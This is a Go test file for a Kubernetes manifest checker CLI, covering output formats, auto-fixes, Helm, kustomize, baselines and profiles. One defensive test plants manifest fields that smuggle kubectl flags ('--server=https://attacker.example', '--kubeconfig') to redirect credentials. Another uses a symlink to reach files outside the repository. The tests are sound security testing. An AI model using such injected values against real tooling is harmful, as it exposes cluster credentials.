package cli

import (
	"bytes"
	"encoding/json"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
)

func run(t *testing.T, args ...string) (int, string, string) {
	t.Helper()
	var out, errb bytes.Buffer
	app := &App{Name: "k8s-guardian", Version: "test", Stdout: &out, Stderr: &errb}
	code := app.Run(args)
	return code, out.String(), errb.String()
}

const (
	secure   = "../../examples/secure-deployment.yaml"
	insecure = "../../examples/insecure-deployment.yaml"
	costly   = "../../examples/costly-app.yaml"
	orgRules = "../../examples/rules"
)

func copyFile(t *testing.T, src string) string {
	t.Helper()
	data, err := os.ReadFile(src)
	if err != nil {
		t.Fatal(err)
	}
	dst := filepath.Join(t.TempDir(), filepath.Base(src))
	if err := os.WriteFile(dst, data, 0o644); err != nil {
		t.Fatal(err)
	}
	return dst
}

func TestProgramName(t *testing.T) {
	for in, want := range map[string]string{
		"/usr/local/bin/k8s-guardian":  "k8s-guardian",
		"/usr/local/bin/kubectl-guard": "kubectl guard",
		`C:\bin\kubectl-guard.exe`:     "kubectl guard",
	} {
		if runtime.GOOS != "windows" && strings.Contains(in, `\`) {
			continue
		}
		if got := ProgramName(in); got != want {
			t.Errorf("ProgramName(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestCheckExitCodes(t *testing.T) {
	if code, out, _ := run(t, "check", "-f", secure); code != ExitOK || !strings.Contains(out, "no issues") {
		t.Errorf("secure: code %d, out %q", code, out)
	}
	code, out, _ := run(t, "-f", insecure) // kubectl-plugin style shorthand
	if code != ExitFindings || !strings.Contains(out, "KG001") {
		t.Errorf("insecure: code %d, out %q", code, out)
	}
	if code, _, _ := run(t, "check", "-f", insecure, "--skip", "KG001,KG002,KG003,KG004,KG010,KG011", "--fail-on", "error"); code != ExitOK {
		t.Errorf("skipping all errors should pass, got %d", code)
	}
	if code, _, errOut := run(t, "check", "-f", insecure, "--ai"); code != ExitError || !strings.Contains(errOut, "--ai requires --fix") {
		t.Errorf("--ai without --fix: code %d, %q", code, errOut)
	}
	if code, _, _ := run(t, "check", "-f", "does-not-exist.yaml"); code != ExitError {
		t.Errorf("missing file should be exit 2, got %d", code)
	}
}

func TestJSONOutput(t *testing.T) {
	_, out, _ := run(t, "check", "-f", insecure, "-o", "json")
	var res struct {
		Findings []map[string]any `json:"findings"`
		Summary  struct{ Errors, Warnings, Fixable int }
	}
	if err := json.Unmarshal([]byte(out), &res); err != nil {
		t.Fatalf("invalid JSON: %v\n%s", err, out)
	}
	if res.Summary.Errors != 6 || res.Summary.Fixable != 1 || len(res.Findings) != 12 {
		t.Errorf("unexpected summary %+v (%d findings)", res.Summary, len(res.Findings))
	}
}

func TestGitHubFormat(t *testing.T) {
	dir := t.TempDir()
	summary, output := filepath.Join(dir, "summary.md"), filepath.Join(dir, "output")
	t.Setenv("GITHUB_STEP_SUMMARY", summary)
	t.Setenv("GITHUB_OUTPUT", output)
	code, out, _ := run(t, "check", "-f", insecure, "--format", "github")
	if code != ExitFindings {
		t.Errorf("expected exit 1, got %d", code)
	}
	if !strings.Contains(out, "::error file=../../examples/insecure-deployment.yaml,line=19,title=KG001 resource-requests::Deployment/web (container \"nginx\"): missing resources.requests") {
		t.Errorf("missing annotation:\n%s", out)
	}
	s, _ := os.ReadFile(summary)
	if !strings.Contains(string(s), "| ❌ | `KG001` resource-requests |") {
		t.Errorf("unexpected summary:\n%s", s)
	}
	o, _ := os.ReadFile(output)
	if !strings.Contains(string(o), "errors=6\n") || !strings.Contains(string(o), "fixable=1\n") {
		t.Errorf("unexpected outputs:\n%s", o)
	}
}

func TestFixInPlace(t *testing.T) {
	path := copyFile(t, insecure)
	code, _, errOut := run(t, "check", "-f", path, "--fix")
	if code != ExitFindings { // KG010 (:latest) can't be fixed without --ai
		t.Errorf("expected remaining findings, got exit %d", code)
	}
	if !strings.Contains(errOut, "applied 1 fix(es)") || !strings.Contains(errOut, "4 more with --fix --unsafe-fixes") {
		t.Errorf("unexpected report:\n%s", errOut)
	}
	fixed, _ := os.ReadFile(path)
	if !strings.Contains(string(fixed), "# TODO pin me") || !strings.Contains(string(fixed), "type: RuntimeDefault") || strings.Contains(string(fixed), "runAsNonRoot") {
		t.Errorf("unexpected fixed file:\n%s", fixed)
	}
	// Idempotent: a second run changes nothing.
	run(t, "check", "-f", path, "--fix")
	again, _ := os.ReadFile(path)
	if !bytes.Equal(fixed, again) {
		t.Error("second --fix run changed the file")
	}
	// --stdout leaves the file untouched.
	orig := copyFile(t, insecure)
	before, _ := os.ReadFile(orig)
	_, out, _ := run(t, "check", "-f", orig, "--fix", "--stdout")
	after, _ := os.ReadFile(orig)
	if !bytes.Equal(before, after) || !strings.Contains(out, "type: RuntimeDefault") {
		t.Error("--stdout must print the fix and not touch the file")
	}
	// --unsafe-fixes applies the rest; host access stays as it is.
	_, out, errOut = run(t, "check", "-f", orig, "--fix", "--stdout", "--unsafe-fixes")
	if !strings.Contains(errOut, "applied 5 fix(es)") || !strings.Contains(out, "runAsNonRoot: true") || !strings.Contains(out, "hostNetwork: true") {
		t.Errorf("unexpected --unsafe-fixes result:\n%s\n%s", errOut, out)
	}
	if code, _, errOut := run(t, "check", "-f", orig, "--unsafe-fixes"); code != ExitError || !strings.Contains(errOut, "requires --fix") {
		t.Errorf("--unsafe-fixes without --fix: %d %s", code, errOut)
	}
}

func TestCustomRules(t *testing.T) {
	_, out, _ := run(t, "check", "-f", costly, "--rules", orgRules)
	if !strings.Contains(out, "ORG004") || strings.Contains(out, "ORG001") {
		t.Errorf("unexpected custom findings:\n%s", out)
	}
	if code, out, _ := run(t, "rule", "validate", orgRules); code != ExitOK || !strings.Contains(out, "4 custom rule(s)") {
		t.Errorf("rule validate: %d %q", code, out)
	}
	_, out, _ = run(t, "rules", "--rules", orgRules)
	for _, id := range []string{"KG017", "ORG004", "LV004", "DF001"} {
		if !strings.Contains(out, id) {
			t.Errorf("rules listing misses %s", id)
		}
	}
}

func TestCostJSON(t *testing.T) {
	code, out, _ := run(t, "cost", "-f", costly, "--format", "json", "--cpu-hour", "0.05", "--gib-hour", "0.01")
	if code != ExitOK {
		t.Fatalf("exit %d", code)
	}
	var res struct {
		Workloads []struct {
			Resource    string
			MinReplicas int
			MaxReplicas int
			MonthlyMin  float64
		}
	}
	if err := json.Unmarshal([]byte(out), &res); err != nil {
		t.Fatal(err)
	}
	w := res.Workloads[0]
	// 4 replicas × (4 CPU × 0.05 + 8 GiB × 0.01) × 730 h
	if w.MinReplicas != 4 || w.MaxReplicas != 10 || int(w.MonthlyMin+0.5) != 818 {
		t.Errorf("unexpected estimate %+v", w)
	}
}

// fakeKubectl puts testdata/fakebin (a scripted kubectl) first in PATH.
func fakeKubectl(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("fake kubectl is a bash script")
	}
	dir, _ := filepath.Abs("testdata/fakebin")
	t.Setenv("PATH", dir+string(os.PathListSeparator)+os.Getenv("PATH"))
}

func TestLiveAndDiffWithFakeCluster(t *testing.T) {
	fakeKubectl(t)
	code, out, _ := run(t, "check", "-f", costly, "--live", "--skip", "KG003,KG005,KG006,KG007,KG008,KG009,KG013,KG014,KG016")
	if code != ExitFindings {
		t.Errorf("expected findings, got %d", code)
	}
	for _, want := range []string{"LV003", "LV004", "only has 9 left", "LV005"} {
		if !strings.Contains(out, want) {
			t.Errorf("--live output misses %q:\n%s", want, out)
		}
	}
	code, out, _ = run(t, "diff", "-f", costly)
	if code != ExitFindings {
		t.Errorf("diff with an immutable selector change must fail, got %d", code)
	}
	for _, want := range []string{"v1.29.4", "DF001", "HorizontalPodAutoscaler/orders-api [shop]  new", "DF006", "DF005"} {
		if !strings.Contains(out, want) {
			t.Errorf("diff output misses %q:\n%s", want, out)
		}
	}
	code, out, _ = run(t, "diff", "-f", secure, "-o", "json")
	var res struct{ Objects []struct{ Status string } }
	if err := json.Unmarshal([]byte(out), &res); err != nil || code != ExitOK || res.Objects[0].Status != "new" {
		t.Errorf("unexpected diff json (%d): %s", code, out)
	}
}

func TestKustomize(t *testing.T) {
	fakeKubectl(t)
	dir := "testdata/kustomize/app"
	code, out, _ := run(t, "check", "-k", dir)
	if code != ExitFindings || !strings.Contains(out, "testdata/kustomize/app (kustomize)  Pod/p") || !strings.Contains(out, "KG010") {
		t.Errorf("-k: code %d\n%s", code, out)
	}
	// -f on a kustomization directory renders it as well, and --fix prints
	// the fixed YAML because rendered output can't be written back.
	_, out, _ = run(t, "check", "-f", dir, "--fix")
	if !strings.Contains(out, "namespace: shop") || !strings.Contains(out, "allowPrivilegeEscalation: false") {
		t.Errorf("fixed kustomize output:\n%s", out)
	}
	if code, _, errOut := run(t, "check", "-k", "testdata"); code != ExitError || !strings.Contains(errOut, "no kustomization.yaml") {
		t.Errorf("-k on a plain dir: %d %s", code, errOut)
	}
}

func TestCostUsage(t *testing.T) {
	fakeKubectl(t)
	code, out, errOut := run(t, "cost", "-f", costly, "-f", insecure, "--usage")
	if code != ExitOK {
		t.Fatalf("exit %d: %s", code, errOut)
	}
	// orders-api requests 4 CPU / 8Gi but uses ~15m / 48Mi.
	for _, want := range []string{`"api" uses cpu 15m / memory 48Mi (requests 4 / 8Gi): suggest cpu 30m, memory 80Mi`, "POTENTIAL SAVINGS", "sampled from 2 running pod(s)"} {
		if !strings.Contains(out, want) {
			t.Errorf("missing %q in:\n%s", want, out)
		}
	}
	if !strings.Contains(errOut, "Deployment/web: could not read usage: is metrics-server installed?") {
		t.Errorf("expected a metrics note, got %q", errOut)
	}
}

// A manifest from an untrusted pull request must never be able to inject
// kubectl flags (e.g. redirect the credentials with --server).
func TestLiveRejectsKubectlFlagInjection(t *testing.T) {
	fakeKubectl(t)
	log := filepath.Join(t.TempDir(), "calls")
	t.Setenv("FAKE_KUBECTL_LOG", log)
	evil := filepath.Join(t.TempDir(), "evil.yaml")
	os.WriteFile(evil, []byte(`apiVersion: apps/v1
kind: Deployment
metadata:
  name: "--kubeconfig=/tmp/x"
  namespace: "--server=https://attacker.example"
spec:
  selector: {matchLabels: {"--raw": "/api"}}
  template:
    metadata: {labels: {"--raw": "/api"}}
    spec:
      containers: [{name: c, image: "r.io/a:1"}]
`), 0o600)
	_, out, _ := run(t, "check", "-f", evil, "--live")
	run(t, "diff", "-f", evil)
	run(t, "cost", "-f", evil, "--usage")
	calls, _ := os.ReadFile(log)
	for _, bad := range []string{"attacker", "--kubeconfig", "--raw"} {
		if strings.Contains(string(calls), bad) {
			t.Errorf("kubectl received %q:\n%s", bad, calls)
		}
	}
	if !strings.Contains(out, `LV002  invalid namespace "--server=https://attacker.example"`) {
		t.Errorf("expected an invalid-namespace finding:\n%s", out)
	}
	if code, _, errOut := run(t, "audit", "deployments", "-n", "x --server=y"); code != ExitError || !strings.Contains(errOut, "invalid namespace") {
		t.Errorf("audit accepted a malicious namespace: %d %s", code, errOut)
	}
}

// --fix must never drop documents it does not understand.
func TestFixKeepsNonObjectDocuments(t *testing.T) {
	path := filepath.Join(t.TempDir(), "mixed.yaml")
	os.WriteFile(path, []byte("# header\n---\napiVersion: v1\nkind: Pod\nmetadata: {name: p}\nspec:\n  containers: [{name: c, image: nginx}]\n---\n- a list document\n- kept as is\n---\njust a scalar\n"), 0o600)
	run(t, "check", "-f", path, "--fix")
	out, _ := os.ReadFile(path)
	for _, want := range []string{"# header", "allowPrivilegeEscalation: false", "- a list document", "- kept as is", "just a scalar"} {
		if !strings.Contains(string(out), want) {
			t.Errorf("missing %q after --fix:\n%s", want, out)
		}
	}
}

// Walking a repository must not fail on unrelated YAML (templates,
// dependencies), but a broken Kubernetes manifest must still fail.
func TestDirectoryWalkIsTolerantButNotBlind(t *testing.T) {
	dir := t.TempDir()
	os.MkdirAll(filepath.Join(dir, "k8s"), 0o755)
	os.MkdirAll(filepath.Join(dir, "node_modules", "x"), 0o755)
	os.MkdirAll(filepath.Join(dir, "templates"), 0o755)
	data, _ := os.ReadFile(secure)
	os.WriteFile(filepath.Join(dir, "k8s", "app.yaml"), data, 0o600)
	os.WriteFile(filepath.Join(dir, "node_modules", "x", "bad.yml"), []byte("key: [unclosed\n"), 0o600)
	os.WriteFile(filepath.Join(dir, "templates", "values.yaml"), []byte("name: {{ app }}\n  bad: [x\n"), 0o600)
	if code, out, errOut := run(t, "check", "-f", dir); code != ExitOK || !strings.Contains(out, "no issues") {
		t.Errorf("unrelated YAML broke the check: %d %s %s", code, out, errOut)
	}
	os.WriteFile(filepath.Join(dir, "k8s", "broken.yaml"), []byte("apiVersion: v1\nkind: Pod\nmetadata: {name: [x\n"), 0o600)
	if code, _, _ := run(t, "check", "-f", dir); code != ExitError {
		t.Errorf("a broken manifest must fail the check, got %d", code)
	}
}

// A pull request must not be able to make the walk read or rewrite files
// outside the repository through a symlink (e.g. k8s/app.yaml -> ~/.kube/config).
func TestWalkNeverFollowsSymlinksOutOfTheRepo(t *testing.T) {
	base := t.TempDir()
	repo, outside := filepath.Join(base, "repo"), filepath.Join(base, "outside")
	os.MkdirAll(filepath.Join(repo, "k8s"), 0o755)
	os.MkdirAll(outside, 0o755)
	secret := []byte("apiVersion: v1\nkind: Pod\nmetadata: {name: private}\nspec:\n  containers: [{name: c, image: nginx}]\n# token=supersecret\n")
	target := filepath.Join(outside, "private.yaml")
	os.WriteFile(target, secret, 0o600)
	if err := os.Symlink(target, filepath.Join(repo, "k8s", "app.yaml")); err != nil {
		t.Skipf("symlinks not available: %v", err) // Windows without the privilege
	}
	os.Symlink(outside, filepath.Join(repo, "linked-dir"))
	_, out, errOut := run(t, "check", "-f", repo, "--fix")
	if data, _ := os.ReadFile(target); string(data) != string(secret) {
		t.Fatalf("a file outside the repository was rewritten:\n%s", data)
	}
	if strings.Contains(out+errOut, "private") && !strings.Contains(errOut, "skipped symlink") {
		t.Errorf("the symlinked file was read:\n%s\n%s", out, errOut)
	}
	if !strings.Contains(errOut, "skipped symlink") {
		t.Errorf("expected a warning about skipped symlinks, got %q", errOut)
	}
}

// Cross-file rules must see every input in --fix mode too.
func TestFixValidatesFilesTogether(t *testing.T) {
	dir := t.TempDir()
	os.WriteFile(filepath.Join(dir, "deploy.yaml"), []byte("apiVersion: apps/v1\nkind: Deployment\nmetadata: {name: web}\nspec:\n  template:\n    spec:\n      containers: [{name: web, image: nginx:1.27}]\n"), 0o600)
	os.WriteFile(filepath.Join(dir, "hpa.yaml"), []byte("apiVersion: autoscaling/v2\nkind: HorizontalPodAutoscaler\nmetadata: {name: web}\nspec:\n  scaleTargetRef: {kind: Deployment, name: web}\n  minReplicas: 2\n  maxReplicas: 5\n"), 0o600)
	for _, args := range [][]string{{"check", "-f", dir}, {"check", "-f", dir, "--fix", "--stdout"}} {
		_, out, errOut := run(t, args...)
		if strings.Contains(out+errOut, "KG015") {
			t.Errorf("%v: KG015 reported although an HPA keeps 2 replicas:\n%s%s", args, out, errOut)
		}
	}
}

func TestHelmValues(t *testing.T) {
	if _, err := exec.LookPath("helm"); err != nil {
		t.Skip("helm not installed")
	}
	const chart = "testdata/chart"
	cases := []struct {
		args      []string
		want, not string
	}{
		{nil, "KG010", ""},
		{[]string{"--values", chart + "/values-prod.yaml"}, "KG015", "KG010"},
		{[]string{"--values", chart + "/values-prod.yaml", "--set", "replicas=3"}, "", "KG015"},
	}
	for _, c := range cases {
		_, out, errOut := run(t, append([]string{"check", "-f", chart}, c.args...)...)
		if c.want != "" && !strings.Contains(out, c.want) || c.not != "" && strings.Contains(out, c.not) {
			t.Errorf("%v: want %q, not %q:\n%s%s", c.args, c.want, c.not, out, errOut)
		}
	}
	// Values only make sense for a chart passed explicitly.
	if code, _, errOut := run(t, "check", "-f", insecure, "--set", "a=b"); code != ExitError || !strings.Contains(errOut, "need a Helm chart") {
		t.Errorf("--set without a chart: %d %s", code, errOut)
	}
}

func TestConfigFile(t *testing.T) {
	src, _ := filepath.Abs(insecure)
	dir := t.TempDir()
	t.Chdir(dir)
	data, _ := os.ReadFile(src)
	os.MkdirAll("k8s", 0o750)
	os.MkdirAll("vendor", 0o750)
	os.WriteFile("k8s/app.yaml", data, 0o600)
	os.WriteFile("vendor/other.yaml", data, 0o600)
	os.WriteFile(".k8s-guardian.yaml", []byte("skip: [KG015]\nseverity: {KG014: error}\nexclude: [vendor]\n"), 0o600)

	_, out, _ := run(t, "check", "-f", ".")
	if strings.Contains(out, "KG015") || strings.Contains(out, "vendor/other.yaml") {
		t.Errorf("config skip/exclude ignored:\n%s", out)
	}
	if !strings.Contains(out, "error   KG014") {
		t.Errorf("severity override ignored:\n%s", out)
	}
	// failOn from the config; an explicit --fail-on still wins.
	os.WriteFile(".k8s-guardian.yaml", []byte("skip: [KG001,KG002,KG003,KG004,KG010,KG011]\nfailOn: warning\n"), 0o600)
	if code, _, _ := run(t, "check", "-f", "k8s"); code != ExitFindings {
		t.Errorf("failOn: warning from the config: exit %d", code)
	}
	if code, _, _ := run(t, "check", "-f", "k8s", "--fail-on", "error"); code != ExitOK {
		t.Errorf("--fail-on error must override the config: exit %d", code)
	}
	// Typos are errors, not silently ignored settings.
	os.WriteFile(".k8s-guardian.yaml", []byte("severity: {KG999: error}\n"), 0o600)
	if code, _, errOut := run(t, "check", "-f", "k8s"); code != ExitError || !strings.Contains(errOut, `unknown rule "KG999"`) {
		t.Errorf("unknown rule in severity: %d %s", code, errOut)
	}
}

func TestBaseline(t *testing.T) {
	src, _ := filepath.Abs(insecure)
	t.Chdir(t.TempDir())
	data, _ := os.ReadFile(src)
	os.WriteFile("app.yaml", data, 0o600)

	if code, _, errOut := run(t, "check", "-f", "app.yaml", "--baseline", "base.json"); code != ExitError || !strings.Contains(errOut, "--update-baseline") {
		t.Errorf("missing baseline: %d %s", code, errOut)
	}
	if code, _, errOut := run(t, "check", "-f", "app.yaml", "--update-baseline", "--baseline", "base.json"); code != ExitOK || !strings.Contains(errOut, "to baseline base.json") {
		t.Fatalf("update-baseline: %d %s", code, errOut)
	}
	code, out, errOut := run(t, "check", "-f", "app.yaml", "--baseline", "base.json")
	if code != ExitOK || !strings.Contains(errOut, "known finding(s) hidden") || strings.Contains(out, "KG0") {
		t.Errorf("known findings must not fail the check: %d\n%s%s", code, out, errOut)
	}
	// Moving the manifest down a few lines keeps findings known; a new
	// container with a :latest image is reported.
	changed := "# a new comment\n\n" + strings.Replace(string(data), "  containers:\n", "  containers:\n        - name: sidecar\n          image: busybox:latest\n", 1)
	os.WriteFile("app.yaml", []byte(changed), 0o600)
	code, out, _ = run(t, "check", "-f", "app.yaml", "--baseline", "base.json")
	if code != ExitFindings || !strings.Contains(out, `"sidecar"`) || strings.Contains(out, `"nginx"`) {
		t.Errorf("only the new container should be reported: %d\n%s", code, out)
	}
	// The config can name the baseline.
	os.WriteFile(".k8s-guardian.yaml", []byte("baseline: base.json\n"), 0o600)
	if _, out, _ := run(t, "check", "-f", "app.yaml"); strings.Contains(out, `"nginx"`) {
		t.Errorf("baseline from the config ignored:\n%s", out)
	}
	if code, _, errOut := run(t, "check", "-f", "app.yaml", "--fix", "--update-baseline"); code != ExitError || !strings.Contains(errOut, "can't be combined") {
		t.Errorf("--fix --update-baseline: %d %s", code, errOut)
	}
}

func TestExportUsesConfigRules(t *testing.T) {
	rulesDir, _ := filepath.Abs("../../examples/rules")
	t.Chdir(t.TempDir())
	os.WriteFile(".k8s-guardian.yaml", []byte("rules: ["+rulesDir+"]\n"), 0o600)
	code, out, errOut := run(t, "export", "vap", "--builtin", "none")
	if code != ExitOK || !strings.Contains(out, "org001") {
		t.Errorf("config rules not exported: %d %s\n%s", code, errOut, out)
	}
}

func TestHelmKubeVersion(t *testing.T) {
	if _, err := exec.LookPath("helm"); err != nil {
		t.Skip("helm not installed")
	}
	chart, _ := filepath.Abs("testdata/chart-kube") // requires Kubernetes ~1.29
	if code, _, errOut := run(t, "check", "-f", chart); code != ExitError || !strings.Contains(errOut, "kubeVersion") {
		t.Errorf("without a version the chart should not render: %d %s", code, errOut)
	}
	if code, out, errOut := run(t, "check", "-f", chart, "--kube-version", "1.29"); code != ExitOK {
		t.Errorf("--kube-version 1.29: %d %s%s", code, out, errOut)
	}
	if code, _, errOut := run(t, "check", "-f", chart, "--kube-version", "latest"); code != ExitError || !strings.Contains(errOut, "invalid Kubernetes version") {
		t.Errorf("invalid version accepted: %d %s", code, errOut)
	}
	// The config file can set it.
	dir := t.TempDir()
	os.WriteFile(filepath.Join(dir, ".k8s-guardian.yaml"), []byte("kubeVersion: v1.29.8\n"), 0o600)
	t.Chdir(dir)
	if code, out, errOut := run(t, "check", "-f", chart); code != ExitOK {
		t.Errorf("kubeVersion from the config: %d %s%s", code, out, errOut)
	}
}

func TestHelmKubeVersionFromCluster(t *testing.T) {
	if _, err := exec.LookPath("helm"); err != nil {
		t.Skip("helm not installed")
	}
	fakeKubectl(t) // reports v1.29.4
	chart, _ := filepath.Abs("testdata/chart-kube")
	if code, out, errOut := run(t, "check", "-f", chart, "--live", "--fix", "--stdout"); code == ExitError || !strings.Contains(out, `version: "v1.29.4"`) {
		t.Errorf("--live should render the chart for the cluster's version: %d %s%s", code, out, errOut)
	}
	if code, out, errOut := run(t, "diff", "-f", chart); code == ExitError {
		t.Errorf("diff should render the chart for the cluster's version: %d %s%s", code, out, errOut)
	}
}

// A mistyped command is not a resource for audit.
func TestUnknownCommandSuggestion(t *testing.T) {
	for word, want := range map[string]string{"chekc": "check", "dif": "diff", "ruls": "rules", "intit": "init", "expor": "export"} {
		code, _, stderr := run(t, word, "-f", "x")
		if code != ExitError || !strings.Contains(stderr, fmt.Sprintf("unknown command %q (did you mean %q?)", word, want)) {
			t.Errorf("%s: exit %d, stderr %q", word, code, stderr)
		}
	}
	for _, word := range []string{"pods", "deployment/web", "xyz"} {
		if s := suggestCommand(word); s != "" {
			t.Errorf("%s: suggested %q", word, s)
		}
	}
}

// A skip list that names no rule is a mistake, not a no-op.
func TestSkipUnknownRule(t *testing.T) {
	code, _, stderr := run(t, "check", "-f", secure, "--skip", "KG006,KG999")
	if code != ExitError || !strings.Contains(stderr, `--skip: unknown rule "KG999"`) {
		t.Errorf("exit %d, stderr %q", code, stderr)
	}
	if code, _, stderr := run(t, "check", "-f", secure, "--skip", "kg006, liveness-probe,LV003,DF001"); code != 0 {
		t.Errorf("known IDs and names rejected: exit %d, %s", code, stderr)
	}
	dir := t.TempDir()
	cfg := filepath.Join(dir, "cfg.yaml")
	if err := os.WriteFile(cfg, []byte("skip: [KG015, readines-probe]\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if code, _, stderr := run(t, "check", "-f", secure, "--config", cfg); code != ExitError || !strings.Contains(stderr, `skip: unknown rule "readines-probe"`) {
		t.Errorf("config: exit %d, stderr %q", code, stderr)
	}
}

func TestRulesJSON(t *testing.T) {
	code, out, stderr := run(t, "rules", "--format", "json", "--rules", "../../examples/rules")
	if code != 0 {
		t.Fatalf("exit %d: %s", code, stderr)
	}
	var list []struct {
		ID, Name, Severity, Description, Scope, Fix, Enforce, Level string
		Custom                                                      bool
	}
	if err := json.Unmarshal([]byte(out), &list); err != nil {
		t.Fatalf("not JSON: %v\n%s", err, out)
	}
	got := map[string]string{}
	custom := 0
	for _, r := range list {
		got[r.ID] = r.Scope + "/" + r.Fix + "/" + r.Severity + "/" + r.Enforce
		if r.Custom {
			custom++
		}
		if r.Name == "" || r.Description == "" {
			t.Errorf("%s: empty name or description", r.ID)
		}
	}
	for id, want := range map[string]string{
		"KG001":  "container/unsafe/error/admission",
		"KG005":  "container/auto/warning/admission",
		"KG013":  "pod/auto/warning/admission",
		"KG016":  "resource/ai/warning/preflight",
		"PS003":  "pod/ai/error/pod-security",
		"LV001":  "live/none/error/preflight",
		"DF001":  "diff/none/error/preflight",
		"ORG001": "resource/ai/error/custom",
	} {
		if got[id] != want {
			t.Errorf("%s = %q, want %q", id, got[id], want)
		}
	}
	if got["PS003"] != "" && listLevel(list, "PS003") != "baseline" {
		t.Errorf("PS003 level = %q", listLevel(list, "PS003"))
	}
	if custom == 0 {
		t.Error("no custom rule from examples/rules")
	}
	if code, _, stderr := run(t, "rules", "-o", "xml"); code != ExitError || !strings.Contains(stderr, `unknown format "xml"`) {
		t.Errorf("unknown format: exit %d, %s", code, stderr)
	}
}

func listLevel(list []struct {
	ID, Name, Severity, Description, Scope, Fix, Enforce, Level string
	Custom                                                      bool
}, id string) string {
	for _, r := range list {
		if r.ID == id {
			return r.Level
		}
	}
	return ""
}

func TestProfileFlag(t *testing.T) {
	if code, out, errOut := run(t, "check", "-f", secure, "--profile", "restricted"); code != ExitOK {
		t.Fatalf("secure manifest should pass restricted: %d\n%s%s", code, out, errOut)
	}
	code, out, errOut := run(t, "check", "-f", insecure, "--profile", "restricted", "--format", "json")
	if code != ExitFindings {
		t.Fatalf("insecure restricted: exit %d\n%s%s", code, out, errOut)
	}
	if !strings.Contains(out, `"ruleId": "PS003"`) || strings.Contains(out, `"ruleId": "KG004"`) {
		t.Errorf("restricted should report PS003 instead of KG004:\n%s", out)
	}
	if code, _, errOut := run(t, "check", "-f", secure, "--profile", "strict"); code != ExitError || !strings.Contains(errOut, "unknown profile") {
		t.Errorf("strict: exit %d, %s", code, errOut)
	}

	dir := t.TempDir()
	cfg := filepath.Join(dir, ".k8s-guardian.yaml")
	if err := os.WriteFile(cfg, []byte("profile: restricted\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	code, out, _ = run(t, "check", "-f", insecure, "--config", cfg, "--format", "text")
	if code != ExitFindings || !strings.Contains(out, "PS003") || strings.Contains(out, "KG004") {
		t.Errorf("config profile: exit %d\n%s", code, out)
	}
	code, out, _ = run(t, "check", "-f", insecure, "--config", cfg, "--profile", "none", "--format", "text")
	if code != ExitFindings || strings.Contains(out, "PS003") || !strings.Contains(out, "KG004") {
		t.Errorf("--profile none should restore built-ins: exit %d\n%s", code, out)
	}
}

func TestMarkdownFile(t *testing.T) {
	path := filepath.Join(t.TempDir(), "report.md")
	code, _, errOut := run(t, "check", "-f", insecure, "--format", "github", "--markdown-file", path)
	if code != ExitFindings {
		t.Fatalf("exit %d: %s", code, errOut)
	}
	b, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(b), "k8s-guardian") || !strings.Contains(string(b), "KG004") {
		t.Errorf("markdown report:\n%s", b)
	}
}
